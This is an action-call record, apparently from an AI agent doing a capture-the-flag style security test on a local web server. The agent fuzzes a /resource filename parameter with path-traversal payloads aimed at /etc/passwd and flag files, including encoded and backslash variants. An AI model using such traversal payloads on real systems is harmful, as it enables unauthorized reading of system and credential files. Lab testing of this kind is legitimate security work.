# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 /resource 绝对路径、反斜杠、浅层遍历等变体","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":8,"url":"http://127.0.0.1:32817/resource?filename={{params(fn)}}","variables":{"fn":["/etc/passwd","css/../../etc/passwd","css/../../../etc/passwd","..%252f..%252f..%252fetc%252fpasswd","js/bootstrap.bundle.min.js","flag.txt","flag","..\\..\\..\\..\\etc\\passwd"]}},"identifier":"test_resource_variants4"}
```

